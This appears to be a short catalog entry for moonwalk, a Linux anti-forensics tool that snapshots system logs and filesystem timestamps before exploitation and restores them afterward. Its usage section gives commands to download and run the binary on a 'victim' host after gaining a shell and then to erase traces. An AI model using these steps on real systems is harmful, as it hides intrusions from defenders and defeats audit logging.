---
name: "moonwalk"
url: "https://github.com/mufeedvh/moonwalk"
tagline: "Linux system log and filesystem timestamp remover"
order: 8
added: 2023-02-23
---

moonwalk is a 400 KB single-binary executable that can clear your traces while penetration testing a Unix machine. 

It saves the state of system logs pre-exploitation and reverts that state including the filesystem timestamps post-exploitation leaving zero traces of a ghost in the shell.

**Install:** 

```bash
curl -L https://github.com/mufeedvh/moonwalk/releases/download/v1.0.0/moonwalk_linux -o moonwalk
```

**Usage:** 

```bash
# Start moonwalk straight after getting a shell on the victim Linux endpoint
curl -L https://github.com/mufeedvh/moonwalk/releases/download/v1.0.0/moonwalk_linux -o moonwalk
chmod +x moonwalk
moonwalk start

# Once you are finished, clear your traces 
moonwalk finish
```

![image](https://user-images.githubusercontent.com/100603074/220959174-9c72922f-40cc-4843-bdc8-353cc55a3c51.png)

*Image used from https://github.com/mufeedvh/moonwalk*
